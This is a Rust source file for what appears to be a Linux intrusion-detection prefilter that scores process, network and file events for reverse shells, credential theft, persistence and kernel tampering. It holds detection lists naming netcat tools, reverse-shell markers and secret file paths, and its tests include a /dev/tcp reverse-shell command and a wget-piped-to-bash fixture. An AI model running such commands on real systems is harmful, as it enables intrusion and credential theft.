//! Signature rules and novelty checks that pick candidate windows.

use std::collections::{HashMap, HashSet};
use std::net::SocketAddr;

use serde::{Deserialize, Serialize};

use crate::event::{Event, EventKind, Lane, ProcInfo};
use crate::window::{Window, WindowConfig, Windows};

pub mod guard;
pub mod packs;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Decision {
    /// Freeze now.
    Signature,
    /// Needs a verdict.
    Ambiguous,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Kind {
    ReverseShell,
    SuspiciousExec,
    CredentialAccess,
    PrivilegeEscalation,
    KernelTamper,
    Persistence,
    Exfiltration,
    Anomaly,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Target {
    pub pid: u32,
    pub comm: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub unit: Option<String>,
    /// [`ProcInfo::system_unit`] of the event that flagged it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub system_unit: Option<String>,
    /// [`ProcInfo::start`] of the event that flagged it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub start: Option<u64>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Candidate {
    pub decision: Decision,
    pub kind: Kind,
    pub lane: Lane,
    /// 0..1.
    pub score: f64,
    /// The rule that decided, e.g. `shell_connect`.
    pub rule: String,
    /// Other rules that fired on the same event.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub also: Vec<String>,
    pub signal: String,
    pub reason: String,
    pub target: Target,
    pub window: Window,
}

#[derive(Debug, Clone)]
pub struct PrefilterConfig {
    pub window: WindowConfig,
    /// Novelty learns for this long after the first event, then flags first-seen pairs.
    /// `None` turns novelty off.
    pub learning_ns: Option<u64>,
    /// Processes allowed to call bpf(), by name.
    pub bpf_allow: Vec<String>,
}

impl Default for PrefilterConfig {
    fn default() -> Self {
        PrefilterConfig {
            window: WindowConfig::default(),
            learning_ns: Some(10 * 60 * 1_000_000_000),
            bpf_allow: vec!["nyrend".into()],
        }
    }
}

/// First-seen `parent -> child exe` pairs and outbound destinations, per scope.
#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Baseline {
    pub execs: HashMap<String, HashSet<String>>,
    pub dests: HashMap<String, HashSet<String>>,
}

impl Baseline {
    /// Records the entry; true when it was new.
    fn learn(map: &mut HashMap<String, HashSet<String>>, scope: &str, item: String) -> bool {
        map.entry(scope.to_string()).or_default().insert(item)
    }
}

pub struct Prefilter {
    cfg: PrefilterConfig,
    windows: Windows,
    baseline: Baseline,
    first_ts: Option<u64>,
}

struct Hit {
    decision: Decision,
    kind: Kind,
    score: f64,
    rule: &'static str,
    signal: String,
    reason: String,
}

impl Hit {
    fn new(decision: Decision, kind: Kind, score: f64, rule: &'static str) -> Self {
        Hit {
            decision,
            kind,
            score,
            rule,
            signal: String::new(),
            reason: String::new(),
        }
    }

    fn says(mut self, signal: impl Into<String>, reason: impl Into<String>) -> Self {
        self.signal = signal.into();
        self.reason = reason.into();
        self
    }

    fn rank(&self) -> (bool, f64) {
        (self.decision == Decision::Signature, self.score)
    }
}

use Decision::{Ambiguous, Signature};

impl Prefilter {
    pub fn new(cfg: PrefilterConfig) -> Self {
        Prefilter {
            windows: Windows::new(cfg.window),
            cfg,
            baseline: Baseline::default(),
            first_ts: None,
        }
    }

    pub fn with_baseline(mut self, baseline: Baseline) -> Self {
        self.baseline = baseline;
        self
    }

    /// The current window of the tree `p` belongs to.
    pub fn window_of(&self, p: &ProcInfo) -> Window {
        self.windows.snapshot(&crate::window::root_of(p))
    }

    pub fn baseline(&self) -> &Baseline {
        &self.baseline
    }

    /// Adds the event to its window and returns a candidate when any rule fires.
    pub fn push(&mut self, ev: Event) -> Option<Candidate> {
        let first = *self.first_ts.get_or_insert(ev.ts);
        let learning = match self.cfg.learning_ns {
            None => None,
            Some(l) => Some(ev.ts < first.saturating_add(l)),
        };
        let root = self.windows.push(ev.clone());
        let mut hits = {
            let events: Vec<&Event> = self.windows.events(&root).collect();
            let (_, earlier) = events.split_last()?;
            rules(&ev, earlier, &self.cfg)
        };
        if let Some(learning) = learning {
            hits.extend(self.novelty(&ev, learning));
        }
        if hits.is_empty() {
            return None;
        }
        hits.sort_by(|a, b| b.rank().partial_cmp(&a.rank()).unwrap());
        let lane = ev.kind.lane();
        let target = Target {
            pid: ev.proc.pid,
            comm: ev.proc.comm.clone(),
            unit: ev.proc.unit.clone(),
            system_unit: ev.proc.system_unit.clone(),
            start: ev.proc.start,
        };
        let mut hits = hits.into_iter();
        let best = hits.next()?;
        Some(Candidate {
            decision: best.decision,
            kind: best.kind,
            lane,
            score: best.score,
            rule: best.rule.into(),
            also: hits.map(|h| h.rule.to_string()).collect(),
            signal: best.signal,
            reason: best.reason,
            target,
            window: self.windows.snapshot(&root),
        })
    }

    fn novelty(&mut self, ev: &Event, learning: bool) -> Option<Hit> {
        let p = &ev.proc;
        // Without a unit or a known parent there is nothing to scope "first seen" by.
        if p.unit.is_none() && p.ancestry.is_empty() {
            return None;
        }
        // The kernel's and systemd's own helpers: module autoload, generators, exec stubs.
        if kernel_child(p) || p.parent_comm().is_some_and(|c| c.starts_with('(')) {
            return None;
        }
        let scope = novelty_scope(p);
        let (map, item, lane_word) = match &ev.kind {
            EventKind::Exec { filename, .. } => {
                let parent = p.parent_comm().unwrap_or("?");
                (
                    &mut self.baseline.execs,
                    format!("{parent} -> {filename}"),
                    "exec",
                )
            }
            EventKind::Connect { dst, .. } if !local(dst) => {
                (&mut self.baseline.dests, dst.to_string(), "destination")
            }
            _ => return None,
        };
        if !Baseline::learn(map, &scope, item.clone()) || learning {
            return None;
        }
        Some(Hit::new(Ambiguous, Kind::Anomaly, 0.35, "novelty").says(
            format!("first {lane_word} {item}"),
            format!("{item} not seen in {scope} during learning"),
        ))
    }
}

/// `ev` and an earlier sibling (same parent) are the two ends of a download piped into a shell
/// reading stdin, `curl -s url | sh` or `wget -qO- url | bash`. Either end may exec first.
fn piped_fetch<'a>(ev: &Event, earlier: impl IntoIterator<Item = &'a Event>) -> bool {
    let EventKind::Exec { filename, argv } = &ev.kind else {
        return false;
    };
    let (shell, fetch) = (stdin_shell(filename, argv), fetcher(filename, argv));
    (shell || fetch)
        && earlier.into_iter().any(|e| {
            e.proc.ppid == ev.proc.ppid
                && matches!(&e.kind, EventKind::Exec { filename, argv }
                    if (shell && fetcher(filename, argv)) || (fetch && stdin_shell(filename, argv)))
        })
}

fn stdin_shell(filename: &str, argv: &[String]) -> bool {
    is_shell(basename(filename))
        && argv.len() <= 2
        && argv.iter().skip(1).all(|a| a == "-s" || a == "-")
}

/// A downloader, also BSD `fetch` and the busybox applets (`busybox wget -O- url`).
fn fetcher(filename: &str, argv: &[String]) -> bool {
    let bin = basename(filename);
    is_transfer(bin)
        || bin == "fetch"
        || (bin == "busybox" && argv.get(1).is_some_and(|a| is_transfer(a)))
}

fn rules(ev: &Event, earlier: &[&Event], cfg: &PrefilterConfig) -> Vec<Hit> {
    let p = &ev.proc;
    let name = p.name();
    let service = service_origin(p);
    let mut hits = Vec::new();
    match &ev.kind {
        EventKind::Connect { dst, .. } if !local(dst) => {
            if is_shell(name) {
                hits.push(
                    Hit::new(Signature, Kind::ReverseShell, 0.95, "shell_connect").says(
                        format!("{name} connect {dst}"),
                        "a shell opened an outbound connection",
                    ),
                );
            }
            if is_netcat(name) {
                let exec = has_any(&p.cmdline, &[" -e ", " -c ", "exec:", "system:"]);
                let h = if exec || service.is_some() {
                    Hit::new(Signature, Kind::ReverseShell, 0.9, "netcat_connect")
                } else {
                    Hit::new(Ambiguous, Kind::ReverseShell, 0.6, "netcat_connect")
                };
                hits.push(h.says(
                    format!("{name} connect {dst}"),
                    if exec {
                        "netcat-style tool connecting out with a command attached"
                    } else {
                        "netcat-style tool connecting out"
                    },
                ));
            } else if let Some(svc) =
                service.filter(|_| is_interpreter(name) && !is(&p.comm, SERVICES))
            {
                hits.push(
                    Hit::new(
                        Signature,
                        Kind::ReverseShell,
                        0.9,
                        "service_interpreter_connect",
                    )
                    .says(
                        format!("{name} connect {dst}"),
                        format!("interpreter spawned under {svc} connecting out"),
                    ),
                );
            }
            if (is_transfer(name) || is_netcat(name) || is_interpreter(name))
                && let Some(path) = earlier.iter().rev().find_map(|e| sensitive_read(e))
            {
                hits.push(
                    Hit::new(Signature, Kind::Exfiltration, 0.85, "read_then_connect").says(
                        format!("{name} connect {dst} after reading {path}"),
                        "a sensitive file was read and the same tree connected out",
                    ),
                );
            }
        }
        EventKind::Exec { filename, argv } => {
            let new = basename(filename);
            if (is_shell(new) || is_interpreter(new)) && p.parent_comm().is_some_and(is_netcat) {
                hits.push(
                    Hit::new(Signature, Kind::ReverseShell, 0.95, "netcat_spawned_shell").says(
                        format!("{} -> {new}", p.parent_comm().unwrap_or("?")),
                        "a shell was started by a netcat-style tool",
                    ),
                );
            }
            let joined = argv.join(" ");
            if (is_shell(new) || is_interpreter(new)) && has_any(&joined, REVERSE_MARKERS) {
                let h = if service.is_some() {
                    Hit::new(Signature, Kind::ReverseShell, 0.95, "reverse_shell_cmdline")
                } else {
                    Hit::new(Ambiguous, Kind::ReverseShell, 0.7, "reverse_shell_cmdline")
                };
                hits.push(h.says(
                    format!("exec {}", clip(&joined, 120)),
                    "command line looks like a reverse shell",
                ));
            }
            if let Some(svc) = &service
                && (is_shell(new) || is_interpreter(new))
            {
                hits.push(
                    Hit::new(
                        Ambiguous,
                        Kind::SuspiciousExec,
                        0.6,
                        "service_spawned_shell",
                    )
                    .says(
                        format!("{} -> {new}", p.parent_comm().unwrap_or("?")),
                        format!("{svc} started a shell or interpreter"),
                    ),
                );
            }
            // Without a unit or a known parent there is nothing to place the process by.
            let unplaced = p.unit.is_none() && p.ancestry.is_empty();
            if is(new, ROOT_TOOLS) && !login_session(p) && !unit_command(p) && !unplaced {
                hits.push(
                    Hit::new(
                        Ambiguous,
                        Kind::SuspiciousExec,
                        0.6,
                        "root_tool_outside_session",
                    )
                    .says(
                        format!("{} -> {new}", p.parent_comm().unwrap_or("?")),
                        "sudo, su or docker run outside a login session",
                    ),
                );
            }
            let dropped = earlier.iter().rev().find(
                |e| matches!(&e.kind, EventKind::Open { path, write: true } if path == filename),
            );
            if let Some(w) = dropped {
                let writer = w.proc.name();
                if is_transfer(writer) || service.is_some() || in_tmp(filename) {
                    hits.push(
                        Hit::new(Signature, Kind::SuspiciousExec, 0.9, "download_exec").says(
                            format!("exec {filename} written by {writer}"),
                            "a file written moments ago in this tree was executed",
                        ),
                    );
                }
            }
            if in_tmp(filename) {
                let h = if service.is_some() {
                    Hit::new(Signature, Kind::SuspiciousExec, 0.85, "tmp_exec")
                } else {
                    Hit::new(Ambiguous, Kind::SuspiciousExec, 0.5, "tmp_exec")
                };
                hits.push(h.says(
                    format!("exec {filename}"),
                    "executable started from a world-writable directory",
                ));
            }
            if piped_fetch(ev, earlier.iter().copied()) {
                let h = if service.is_some() {
                    Hit::new(Signature, Kind::SuspiciousExec, 0.9, "pipe_to_shell")
                } else {
                    Hit::new(Ambiguous, Kind::SuspiciousExec, 0.65, "pipe_to_shell")
                };
                hits.push(h.says(
                    format!("download piped to {new}"),
                    "a shell reading stdin next to a downloader",
                ));
            }
        }
        EventKind::Open { path, write: false } => {
            if SHADOW.contains(&path.as_str()) && !is(name, SHADOW_READERS) {
                hits.push(
                    Hit::new(Signature, Kind::CredentialAccess, 0.9, "credential_read").says(
                        format!("{name} read {path}"),
                        "password hashes read by a tool that is not an auth component",
                    ),
                );
            } else if ssh_private_key(path) && !is(name, SSH_CLIENTS) {
                let h = if service.is_some() {
                    Hit::new(Signature, Kind::CredentialAccess, 0.85, "ssh_key_read")
                } else {
                    Hit::new(Ambiguous, Kind::CredentialAccess, 0.55, "ssh_key_read")
                };
                hits.push(h.says(
                    format!("{name} read {path}"),
                    "ssh private key read by a non-ssh tool",
                ));
            }
        }
        EventKind::Open { path, write: true } => {
            if path == "/etc/ld.so.preload" && !is(name, PKG_TOOLS) {
                hits.push(
                    Hit::new(Signature, Kind::Persistence, 0.95, "preload_write").says(
                        format!("{name} write {path}"),
                        "ld.so.preload injects a library into every process",
                    ),
                );
            } else if persistence_path(path) {
                let h = if service.is_some() {
                    Some(Hit::new(
                        Signature,
                        Kind::Persistence,
                        0.9,
                        "persistence_write",
                    ))
                } else if is(name, PKG_TOOLS) || is(name, ADMIN_WRITERS) {
                    None
                } else {
                    Some(Hit::new(
                        Ambiguous,
                        Kind::Persistence,
                        0.55,
                        "persistence_write",
                    ))
                };
                if let Some(h) = h {
                    hits.push(h.says(
                        format!("{name} write {path}"),
                        "write to a persistence location",
                    ));
                }
            }
        }
        EventKind::Ptrace { target_pid } if *target_pid != p.pid => {
            let h = if is(name, DEBUGGERS) {
                Hit::new(Ambiguous, Kind::SuspiciousExec, 0.45, "ptrace_attach")
            } else {
                Hit::new(Signature, Kind::SuspiciousExec, 0.85, "ptrace_attach")
            };
            hits.push(h.says(
                format!("{name} ptrace pid {target_pid}"),
                "attached to another process",
            ));
        }
        // Kernel autoload: modprobe started by a kernel thread.
        // Kernel autoload: modprobe started by a kernel thread, or one whose parent is gone.
        EventKind::ModuleLoad { .. }
            if kernel_child(p)
                || p.cmdline.starts_with("/sbin/modprobe -q -- ")
                || (p.comm == "modprobe" && p.ppid == 0 && p.ancestry.is_empty()) => {}
        EventKind::ModuleLoad { name: module } => {
            let udev = p.unit.as_deref() == Some("systemd-udevd.service")
                || p.ancestry.iter().any(|(_, c)| c == "systemd-udevd");
            let h = if udev {
                Hit::new(Ambiguous, Kind::KernelTamper, 0.4, "module_load")
            } else {
                Hit::new(Signature, Kind::KernelTamper, 0.9, "module_load")
            };
            hits.push(h.says(
                format!("{name} load module {module}"),
                "kernel module loaded",
            ));
        }
        EventKind::Bpf { cmd }
            if p.pid != 1
                && p.unit.as_deref() != Some("init.scope")
                && !cfg.bpf_allow.iter().any(|a| a == name || *a == p.comm) =>
        {
            let h = if p.comm == "systemd" || !BPF_WRITE_CMDS.contains(cmd) {
                Hit::new(Ambiguous, Kind::KernelTamper, 0.45, "bpf_call")
            } else {
                Hit::new(Signature, Kind::KernelTamper, 0.85, "bpf_call")
            };
            hits.push(h.says(
                format!("{name} bpf cmd {cmd}"),
                "bpf() from a process other than nyrend",
            ));
        }
        EventKind::SetUid { from, to: 0 }
            if *from != 0
                && !is(name, SETUID_OK)
                && !is(&p.comm, SETUID_OK)
                && !p.parent_comm().is_some_and(|c| is(c, SETUID_OK)) =>
        {
            let h = if is(name, &["pkexec"]) {
                Hit::new(Ambiguous, Kind::PrivilegeEscalation, 0.6, "setuid_root")
            } else {
                Hit::new(Signature, Kind::PrivilegeEscalation, 0.95, "setuid_root")
            };
            hits.push(h.says(
                format!("{name} setuid {from} -> 0"),
                "became root outside sudo, su or login",
            ));
        }
        _ => {}
    }
    hits
}

const SHELLS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "ash", "fish", "csh", "tcsh", "busybox",
];
const INTERPRETERS: &[&str] = &[
    "python*", "perl*", "ruby*", "php*", "lua*", "node", "nodejs", "pwsh", "tclsh", "awk", "gawk",
];
const NETCATS: &[&str] = &[
    "nc",
    "ncat",
    "netcat",
    "nc.openbsd",
    "nc.traditional",
    "socat",
    "telnet",
];
const TRANSFER: &[&str] = &[
    "curl", "wget", "scp", "sftp", "rsync", "ftp", "tftp", "aria2c",
];
const SERVICES: &[&str] = &[
    "nginx",
    "apache2",
    "httpd",
    "php-fpm*",
    "lighttpd",
    "caddy",
    "gunicorn",
    "uwsgi",
    "java",
    "tomcat*",
    "node",
    "redis-server",
    "mysqld",
    "mariadbd",
    "postgres",
    "mongod",
    "vsftpd",
    "proftpd",
    "exim4",
    "smbd",
    "named",
    "jenkins",
    "grafana",
    "haproxy",
];
const REVERSE_MARKERS: &[&str] = &[
    "/dev/tcp/",
    "/dev/udp/",
    "pty.spawn",
    "socket.socket",
    "fsockopen",
    "TCPSocket",
    "IO::Socket",
    "mkfifo",
    "nc -e",
    "ncat -e",
    "socat ",
    "Net::Socket",
    "dup2(",
];
const SHADOW: &[&str] = &[
    "/etc/shadow",
    "/etc/gshadow",
    "/etc/shadow-",
    "/etc/gshadow-",
    "/etc/security/opasswd",
];
const SHADOW_READERS: &[&str] = &[
    "sudo",
    "su",
    "login",
    "sshd",
    "sshd-session",
    "passwd",
    "chpasswd",
    "unix_chkpwd",
    "useradd",
    "usermod",
    "userdel",
    "groupadd",
    "groupmod",
    "chage",
    "pwck",
    "grpck",
    "vipw",
    "newusers",
    "gpasswd",
    "cron",
    "systemd-logind",
    "polkitd",
    "gdm-session-wor",
    "lightdm",
    "dpkg",
    "pam_*",
];
const SSH_CLIENTS: &[&str] = &[
    "ssh",
    "sshd",
    "sshd-session",
    "ssh-agent",
    "ssh-add",
    "ssh-keygen",
    "ssh-keyscan",
    "git",
    "sftp",
    "scp",
];
const PKG_TOOLS: &[&str] = &[
    "dpkg",
    "apt",
    "apt-get",
    "unattended-upgr",
    "unattended-upgrade",
    "rpm",
    "dnf",
    "yum",
    "snapd",
    "packagekitd",
];
const ADMIN_WRITERS: &[&str] = &[
    "systemctl",
    "systemd",
    "crontab",
    "useradd",
    "usermod",
    "adduser",
    "chpasswd",
    "passwd",
    "vipw",
    "visudo",
    "cloud-init",
    "ssh-copy-id",
];
const DEBUGGERS: &[&str] = &[
    "gdb",
    "lldb",
    "strace",
    "ltrace",
    "perf",
    "rr",
    "valgrind*",
    "gcore",
];
const ROOT_TOOLS: &[&str] = &["sudo", "su", "docker"];

/// Started from an interactive login (ssh, console) or cron, not by a service.
fn login_session(p: &ProcInfo) -> bool {
    p.unit
        .as_deref()
        .is_some_and(|u| u.starts_with("session-") && u.ends_with(".scope"))
        || p.ancestry
            .iter()
            .any(|(_, c)| is(c, &["sshd", "sshd-session", "login", "cron", "atd"]))
}

/// Exec'd by systemd (pid 1) in a `.service` unit: one of the unit file's own commands
/// (`ExecStart`, `ExecStartPre`, ...), such as a container service's `docker run`.
fn unit_command(p: &ProcInfo) -> bool {
    p.ancestry
        .first()
        .is_some_and(|(pid, c)| *pid == 1 && c == "systemd")
        && p.unit.as_deref().is_some_and(|u| u.ends_with(".service"))
}

const SETUID_OK: &[&str] = &[
    "sudo",
    // systemd's own forks before exec: (systemd), (sd-pam), (sudo) ...
    "(*",
    "systemd*",
    "su",
    "login",
    "sshd",
    "sshd-session",
    "cron",
    "atd",
    "systemd",
    "systemd-logind",
    "polkitd",
    "newgrp",
    "passwd",
    "chsh",
    "chfn",
    "gpasswd",
    "unix_chkpwd",
    "doas",
    "gdm-session-wor",
    "lightdm",
];
/// MAP_CREATE, PROG_LOAD, PROG_ATTACH, BTF_LOAD, RAW_TRACEPOINT_OPEN, LINK_CREATE.
const BPF_WRITE_CMDS: &[u32] = &[0, 5, 8, 17, 18, 28];

fn is(name: &str, list: &[&str]) -> bool {
    list.iter().any(|p| match p.strip_suffix('*') {
        Some(prefix) => name.starts_with(prefix),
        None => name == *p,
    })
}

fn is_shell(name: &str) -> bool {
    is(name, SHELLS)
}

fn is_interpreter(name: &str) -> bool {
    is(name, INTERPRETERS)
}

fn is_netcat(name: &str) -> bool {
    is(name, NETCATS)
}

fn is_transfer(name: &str) -> bool {
    is(name, TRANSFER)
}

fn has_any(s: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| s.contains(n))
}

fn basename(path: &str) -> &str {
    path.rsplit('/').next().unwrap_or(path)
}

fn clip(s: &str, n: usize) -> &str {
    match s.char_indices().nth(n) {
        Some((i, _)) => &s[..i],
        None => s,
    }
}

fn local(dst: &SocketAddr) -> bool {
    let ip = dst.ip();
    ip.is_loopback() || ip.is_unspecified()
}

fn in_tmp(path: &str) -> bool {
    ["/tmp/", "/var/tmp/", "/dev/shm/"]
        .iter()
        .any(|d| path.starts_with(d))
}

fn ssh_private_key(path: &str) -> bool {
    let file = basename(path);
    (path.contains("/.ssh/id_") && !file.ends_with(".pub"))
        || (path.starts_with("/etc/ssh/ssh_host_") && file.ends_with("_key"))
}

fn persistence_path(path: &str) -> bool {
    let file = basename(path);
    file == "authorized_keys"
        || file == "authorized_keys2"
        || path.starts_with("/etc/cron")
        || path.starts_with("/var/spool/cron/")
        || path.starts_with("/etc/systemd/system/")
        || path.starts_with("/lib/systemd/system/")
        || path.starts_with("/usr/lib/systemd/system/")
        || user_unit(path)
        || path.starts_with("/etc/init.d/")
        || path == "/etc/rc.local"
        || path.starts_with("/etc/profile.d/")
        || path.starts_with("/etc/sudoers")
}

/// A per-user systemd unit, in a home or system-wide for every user's manager.
fn user_unit(path: &str) -> bool {
    has_any(
        path,
        &[
            "/.config/systemd/user/",
            "/.local/share/systemd/user/",
            "/etc/systemd/user/",
            "/etc/xdg/systemd/user/",
            "/lib/systemd/user/",
        ],
    )
}

/// A secret read by something other than its usual client.
fn sensitive_read(e: &Event) -> Option<&str> {
    let EventKind::Open { path, write: false } = &e.kind else {
        return None;
    };
    let name = e.proc.name();
    let hit = (SHADOW.contains(&path.as_str()) && !is(name, SHADOW_READERS))
        || (ssh_private_key(path) && !is(name, SSH_CLIENTS))
        || ([
            ".aws/credentials",
            ".kube/config",
            ".docker/config.json",
            ".git-credentials",
            ".netrc",
        ]
        .iter()
        .any(|s| path.ends_with(s))
            && !is(
                name,
                &[
                    "aws",
                    "kubectl",
                    "docker",
                    "git",
                    "git-remote-http*",
                    "curl",
                    "helm",
                ],
            ));
    hit.then_some(path.as_str())
}

/// The network-facing service this process descends from, if any.
fn service_origin(p: &ProcInfo) -> Option<String> {
    if let Some(unit) = &p.unit {
        if !unit.ends_with(".service") {
            return None;
        }
        let stem = unit.trim_end_matches(".service");
        let stem = stem.split('@').next().unwrap_or(stem);
        if is(stem, SERVICES) {
            return Some(unit.clone());
        }
    }
    p.ancestry
        .iter()
        .find(|(_, c)| is(c, SERVICES))
        .map(|(_, c)| c.clone())
}

/// Started by a kernel thread (kthreadd is pid 2; its children are kworkers).
fn kernel_child(p: &ProcInfo) -> bool {
    p.ppid == 2
        || p.ancestry
            .iter()
            .any(|(pid, c)| *pid == 2 || c.starts_with("kworker") || c == "kthreadd")
}

/// Where novelty is learned: the unit (session numbers folded) or the oldest known ancestor.
fn novelty_scope(p: &ProcInfo) -> String {
    match &p.unit {
        Some(u) if u.starts_with("session-") && u.ends_with(".scope") => "session.scope".into(),
        Some(u) => u.clone(),
        None => p
            .ancestry
            .iter()
            .rev()
            .find(|(pid, _)| *pid > 2)
            .map(|(_, c)| c.clone())
            .unwrap_or_else(|| p.comm.clone()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::{ProcInfo, Proto};

    fn ev(ts: u64, kind: EventKind) -> Event {
        Event {
            ts,
            proc: ProcInfo {
                pid: 50,
                ppid: 40,
                comm: "worker".into(),
                exe: "/usr/bin/worker".into(),
                uid: 1000,
                cmdline: "worker".into(),
                ancestry: vec![(40, "app".into()), (1, "systemd".into())],
                unit: Some("app.service".into()),
                system_unit: None,
                start: None,
            },
            kind,
        }
    }

    fn connect(ts: u64, dst: &str) -> Event {
        ev(
            ts,
            EventKind::Connect {
                proto: Proto::Tcp,
                dst: dst.parse().unwrap(),
            },
        )
    }

    #[test]
    fn demo_reverse_shell_from_web_service_freezes() {
        // A node app under demo-target.service spawns a /dev/tcp shell.
        let mut e = ev(
            0,
            EventKind::Exec {
                filename: "/bin/sh".into(),
                argv: vec![
                    "sh".into(),
                    "-c".into(),
                    "(exec 3<>/dev/tcp/10.255.255.1/4444) 2>/dev/null; sleep 120".into(),
                ],
            },
        );
        e.proc.comm = "sh".into();
        e.proc.exe = "/bin/sh".into();
        e.proc.ancestry = vec![(40, "node".into()), (1, "systemd".into())];
        e.proc.unit = Some("demo-target.service".into());
        let shell = guard::reverse_shell(&e);
        assert!(shell.is_some());
        let what = crate::decide::describe_event(&e);
        let found = Prefilter::new(PrefilterConfig::default()).push(e.clone());
        let (c, is_guard) = crate::decide::candidate(
            found,
            None,
            shell,
            &e.proc,
            e.kind.lane(),
            &what,
            || unreachable!(),
        )
        .unwrap();
        assert!(is_guard);
        for mode in crate::decide::Mode::ALL {
            let path = crate::decide::decide(
                &c,
                None,
                is_guard,
                &crate::profile::Profile::strict(),
                crate::decide::recorded_unit,
                crate::decide::packaged_fragment,
                crate::decide::DEFAULT_MODEL_THRESHOLD,
                None,
                mode,
            );
            assert_eq!(path, crate::decide::Path::Guard, "{mode:?}");
        }
    }

    #[test]
    fn docker_run_as_a_units_own_command_is_no_root_tool_candidate() {
        let docker = |ancestry: Vec<(u32, String)>, unit: &str| {
            let mut e = ev(
                0,
                EventKind::Exec {
                    filename: "/usr/bin/docker".into(),
                    argv: vec!["docker".into(), "run".into(), "app:1".into()],
                },
            );
            e.proc.comm = "docker".into();
            e.proc.exe = "/usr/bin/docker".into();
            e.proc.uid = 0;
            e.proc.ancestry = ancestry;
            e.proc.unit = Some(unit.into());
            Prefilter::new(PrefilterConfig::default())
                .push(e)
                .map(|c| c.rule)
        };
        let systemd = || vec![(1, "systemd".to_owned())];
        // ExecStart=/usr/bin/docker run ...: the unit file's command, started by systemd.
        assert_ne!(
            docker(systemd(), "app.service").as_deref(),
            Some("root_tool_outside_session")
        );
        // The same docker run from the service's worker, or outside a .service unit: still a candidate.
        assert_eq!(
            docker(
                vec![(40, "node".into()), (1, "systemd".into())],
                "app.service"
            )
            .as_deref(),
            Some("root_tool_outside_session")
        );
        assert_eq!(
            docker(systemd(), "run-r1.scope").as_deref(),
            Some("root_tool_outside_session")
        );
    }

    #[test]
    fn novelty_ignores_unplaced_processes() {
        let mut pf = Prefilter::new(PrefilterConfig {
            learning_ns: Some(1_000),
            ..Default::default()
        });
        assert!(pf.push(connect(0, "10.0.0.1:443")).is_none());
        let mut e = ev(
            3_000,
            EventKind::Exec {
                filename: "/usr/bin/dirname".into(),
                argv: vec!["dirname".into(), "/x".into()],
            },
        );
        e.proc.unit = None;
        e.proc.ancestry.clear();
        assert!(pf.push(e).is_none());
        // The same exec from a process it can place is still flagged.
        let placed = ev(
            4_000,
            EventKind::Exec {
                filename: "/usr/bin/dirname".into(),
                argv: vec!["dirname".into(), "/x".into()],
            },
        );
        assert_eq!(pf.push(placed).unwrap().rule, "novelty");
    }

    /// `argv` exec'd by `pid` under `ppid`, both in a plain service unit.
    fn exec(pid: u32, ppid: u32, ancestry: &[(u32, &str)], argv: &[&str]) -> Event {
        let mut e = ev(
            3_000,
            EventKind::Exec {
                filename: format!("/usr/bin/{}", argv[0]),
                argv: argv.iter().map(|a| a.to_string()).collect(),
            },
        );
        (e.proc.pid, e.proc.ppid) = (pid, ppid);
        (e.proc.comm, e.proc.exe) = (argv[0].into(), format!("/usr/bin/{}", argv[0]));
        e.proc.ancestry = ancestry.iter().map(|(p, c)| (*p, c.to_string())).collect();
        e
    }

    #[test]
    fn download_piped_to_shell_matches_either_exec_order() {
        let up = [(10, "bash"), (1, "systemd")];
        let shell = exec(12, 10, &up, &["bash"]);
        let wget = exec(11, 10, &up, &["wget", "-qO-", "http://x/p.sh"]);
        let busybox = exec(11, 10, &up, &["busybox", "wget", "-O-", "http://x/p.sh"]);
        // The shell side of the pipe exec'd first, then the downloader.
        assert!(piped_fetch(&wget, [&shell]));
        assert!(piped_fetch(&busybox, [&shell]));
        assert!(piped_fetch(&shell, [&wget]));
        assert!(!piped_fetch(&exec(13, 10, &up, &["ls"]), [&shell]));
        let hits = rules(&wget, &[&shell], &PrefilterConfig::default());
        assert!(hits.iter().any(|h| h.rule == "pipe_to_shell"));
    }

    #[test]
    fn user_unit_dirs_are_persistence_paths() {
        for path in [
            "/home/u/.config/systemd/user/x.service",
            "/etc/systemd/user/x.service",
            "/usr/lib/systemd/user/x.service",
        ] {
            assert!(persistence_path(path), "{path}");
        }
    }

    fn exec_from(parent: (u32, &str), filename: &str) -> Event {
        let mut e = ev(
            3_000,
            EventKind::Exec {
                filename: filename.into(),
                argv: vec![filename.into()],
            },
        );
        e.proc.ppid = parent.0;
        e.proc.unit = None;
        e.proc.ancestry = vec![(parent.0, parent.1.to_owned())];
        e
    }

    #[test]
    fn novelty_ignores_kernel_and_systemd_helpers() {
        let mut pf = Prefilter::new(PrefilterConfig {
            learning_ns: Some(1_000),
            ..Default::default()
        });
        assert!(pf.push(connect(0, "10.0.0.1:443")).is_none());
        let kworker = exec_from((612, "kworker/u8:3-flush-253:0"), "/sbin/modprobe");
        assert!(pf.push(kworker).is_none());
        let generator = exec_from(
            (700, "(sd-exec-strv)"),
            "/usr/lib/systemd/system-generators/cloud-init-generator",
        );
        assert!(pf.push(generator).is_none());
        let app = exec_from((800, "app"), "/usr/bin/curl");
        assert_eq!(pf.push(app).unwrap().rule, "novelty");
    }

    #[test]
    fn module_autoload_is_not_a_candidate() {
        let mut pf = Prefilter::new(PrefilterConfig::default());
        let load = |ppid: u32, ancestry: Vec<(u32, String)>| {
            let mut e = ev(
                1_000,
                EventKind::ModuleLoad {
                    name: "tcp_diag".into(),
                },
            );
            e.proc.comm = "modprobe".into();
            e.proc.exe = "/usr/bin/kmod".into();
            e.proc.cmdline = "modprobe tcp_diag".into();
            e.proc.unit = None;
            e.proc.ppid = ppid;
            e.proc.ancestry = ancestry;
            e
        };
        assert!(
            pf.push(load(612, vec![(612, "kworker/u8:3".into())]))
                .is_none()
        );
        assert!(pf.push(load(0, vec![])).is_none());
        let by_root = load(900, vec![(900, "bash".into())]);
        assert_eq!(pf.push(by_root).unwrap().rule, "module_load");
    }

    #[test]
